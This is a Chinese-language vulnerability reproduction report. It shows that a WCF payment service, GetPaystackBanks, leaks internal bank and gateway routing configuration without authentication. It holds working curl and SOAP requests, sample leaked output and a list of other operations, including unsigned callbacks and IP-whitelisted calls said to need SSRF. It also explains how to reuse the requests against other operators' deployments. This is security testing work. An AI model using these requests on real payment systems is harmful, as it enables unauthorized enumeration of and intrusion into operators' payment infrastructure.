# payment-bo WCF PaymentService.GetPaystackBanks 匿名泄露内部银行/网关路由配置

## 1. 前置条件

- 入口：`https://<host>/Services/PaymentService.svc/basic`（SOAP 1.1 绑定；同一 svc 还有 `?wsdl` 可匿名拉契约）
- 零凭据：不需要 Cookie / Authorization / API Key / 调用方 IP 白名单
- 必须同时满足两点，否则拿不到业务数据：
  - `Content-Type: text/xml; charset=utf-8`
  - `SOAPAction` 头与操作名严格匹配：`"http://tempuri.org/IPaymentService/<Op>"`
- 目标前置 AWS CloudFront 时偶发 `403` + 约 986B 国家封锁页：换出口 IP 重试，别判成"已修复"
- 本机有系统代理时必须 `curl --noproxy '*'`，否则代理的拦截页会污染判据

## 2. 复现步骤

### 2.1 取契约，确认操作名与参数

```bash
curl -sk --noproxy '*' "https://<host>/Services/PaymentService.svc?wsdl" -o p.wsdl
# xsd 是分开的，逐个拉：?xsd=xsd0, xsd1, ...
grep -oE '<xs:element name="[^"]+"' p.wsdl | sort -u | head -200
```

操作名来自 `IPaymentService` 契约（本例共 190 个），参数在 `<xs:element name="Op">` 下的 sequence 里。

### 2.2 直连 SOAP 端点（无需任何认证）

```bash
curl -sk --noproxy '*' -D - "https://<host>/Services/PaymentService.svc/basic" \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "http://tempuri.org/IPaymentService/GetPaystackBanks"' \
  --data '<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><GetPaystackBanks xmlns="http://tempuri.org/"/></soap:Body></soap:Envelope>'
```

### 2.3 判据（命中特征）

```
HTTP/1.1 200 OK
<s:Envelope><s:Body>
  <GetPaystackBanksResponse xmlns="http://tempuri.org/">
    <GetPaystackBanksResult>
      <a:data>
        <a:BankData>
          <a:active>true</a:active>
          <a:code>51455</a:code>
          <a:country>Nigeria</a:country>
          <a:currency>NGN</a:currency>
          <a:gateway i:nil="true"/>
          <a:id>925</a:id>
          <a:is_deleted>false</a:is_deleted>
          <a:longcode>51455</a:longcode>
          <a:name>5TT MFB</a:name>
          <a:pay_with_bank>false</a:pay_with_bank>
          <a:slug>5tt-mfb-ng</a:slug>
          <a:type>nuban</a:type>
        </a:BankData>
        ...
```

批量统计（判断是否真泄露、泄露规模）：

```bash
curl -sk --noproxy '*' ... -o banks.xml
grep -c '<a:BankData>' banks.xml                     # 本例 297
grep -o '<a:gateway[^<]*<[^>]*>[^<]*' banks.xml | sort -u
grep -o '<a:country>[^<]*' banks.xml | sort -u        # 本例 Nigeria
grep -o '<a:currency>[^<]*' banks.xml | sort -u       # 本例 NGN
```

泄露字段价值：内部自增 `id`、银行 `code`/`longcode`/`slug`/`type(nuban)`、`is_deleted`/`active`/`pay_with_bank` 业务开关，以及**内部支付网关路由**取值 `emandate` / `ibank` / `digitalbankmandate`。可用于映射对方的支付通道实现与收单路径，为后续针对具体网关构造请求提供枚举值。

### 2.4 阴性对照（必做，排除边缘伪造/SPA 回落）

```bash
# 1) 随机操作名 → 500 ActionNotSupported（ContractFilter mismatch）
curl -sk --noproxy '*' -o - "https://<host>/Services/PaymentService.svc/basic" \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "http://tempuri.org/IPaymentService/ZzqRandomOp9f3a"' \
  --data '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><ZzqRandomOp9f3a xmlns="http://tempuri.org/"/></soap:Body></soap:Envelope>'
# 2) 发 JSON → 415 Unsupported Media Type
```

两条对照成立，才说明 200 的业务数据由目标 WCF 契约路由处理，而非 CDN/代理缓存或伪造页。

## 3. 同一契约的只读操作四态矩阵（筛选思路）

| 响应形态 | 代表操作 | 含义 |
|---|---|---|
| 返回真实配置数据 | `GetPaystackBanks` | 唯一稳定出数据的只读操作，即本条 |
| 业务层拦截 "Merchant ID is not valid" | `GetPendingWithdrawals` / `GetUser` | 需要真实 merchantID，需先有商户上下文 |
| 网络层拦截 "Ip Address has been blocked." ErrorNo=8 | `STPGetExternalTransferPendingWithdrawals` | 内网 IP 白名单，需 SSRF/内网落点 |
| 恒返回空集合 | `GetPaymentFile`、卡列表/表单类 | 无数据，别再耗时间 |
| 空载荷回 OK | Pix / OPay / WebCheckout 回调 | 回调不校验签名，但响应无状态可分，不能证明进入支付状态机 |
| 直达业务层但需真实订单号 | `Pay` / `ApproveDeposit` / `WithdrawConfirm` | 写/审批类，无订单号时不要当作验证成功 |

## 4. 失败时的常见原因

1. **500 ActionNotSupported**：`SOAPAction` 与 Body 根元素名不一致，或少了 `http://tempuri.org/IPaymentService/` 前缀。
2. **415**：Content-Type 不是 `text/xml; charset=utf-8`（`application/soap+xml` 走的是另一套 SOAP 1.2 绑定，路径/头都要变）。
3. **400 空 Body / 成员恒为 0**：复杂 request 对象的子元素没带 DataContract 命名空间（如 `http://schemas.datacontract.org/2004/07/Seavus.F1.BO.Domain.Entities.PaySpot.Request`）。
4. **响应像 HTML 乱码**：`Pay`/`QTLoadManualWithdrawForm` 类操作返回 base64 编码的 HTML，先 base64 解码。
5. **403 + 986B 页面**：CloudFront 国家封锁，换出口 IP，不是修好了。
6. **本机代理拦截**：加 `--noproxy '*'`，改用直连判据。

## 5. 定性与影响面

internal 支付集成配置的匿名泄露：银行清单 + 网关路由 + 内部 ID，可用于枚举支付通道、对齐 code/longcode 与网关取值来构造后续请求。响应中未见商户密钥、账号或玩家 PII，因此严重度定 low；若后续在其它 `*GetPaystack*` / `GetBank*` 操作里取到 key/secret 字段，再上调等级。

## 6. 白标泛化

`payment-bo.<operator-domain>` 是同一套 BoToBet/Seavus 支付中台的部署形态，换 `payment-bo.*` 域名（通常在主站 JS/接口域名里 grep `payment-bo`、`PaymentService.svc` 即可拿到）后直接用本节请求，契约与 SOAPAction 命名空间基本一致。